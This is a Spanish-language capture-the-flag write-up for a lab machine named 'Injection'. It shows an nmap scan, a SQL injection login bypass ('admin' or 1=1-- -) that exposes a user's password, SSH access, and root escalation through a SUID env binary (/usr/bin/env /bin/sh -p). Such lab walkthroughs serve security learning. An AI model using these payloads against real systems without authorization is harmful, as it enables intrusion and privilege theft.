# Injection

Dificultad: Muy fácil

## Reconocimiento

Comenzamos realizando un escaneo general con **nmap** sobre la IP de la máquina víctima para ver que puertos tiene abiertos.

```
sudo nmap -p- --open -sV -sC -sS --min-rate=5000 -n -vvv 172.17.0.2 -oG allPorts
________________________________________________
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack
```

No hay nada especial.

## Explotación

Al acceder mediante el puerto 80 a la web encontramos una página **index.php** con un **panel de login**. Por el nombre de la máquina, intentamos explotarlo con una **SQL Injection**.

Introduciendo "**admin' or 1=1-- -**" para que siempre sea verdadero, y escribiendo cualquier cosa en la **password**, se consigue acceder sin problema.

> Bienvenido Dylan! Has insertado correctamente tu contraseña: KJSDFG789FGSDF78

Probamos la contraseña con el usuario **dylan** en el protocolo **ssh**.

```
ssh dylan@172.17.0.2
```

¡Dentro!

## Escalada

Buscamos permisos SUID en el sistema:

```
find / -perm -4000 2>/dev/null
```

> /usr/bin/chfn\
> /usr/bin/chsh\
> /usr/bin/gpasswd\
> /usr/bin/mount\
> /usr/bin/newgrp\
> /usr/bin/passwd\
> /usr/bin/su\
> /usr/bin/umount\
> /usr/bin/env\
> /usr/lib/dbus-1.0/dbus-daemon-launch-helper\
> /usr/lib/openssh/ssh-keysign

Usando [https://gtfobins.github.io/gtfobins/env/](https://gtfobins.github.io/gtfobins/env/) podemos ver que **env** es un posible punto de entrada.

```
/usr/bin/env /bin/sh -p
whoami
root
```

¡Hecho!
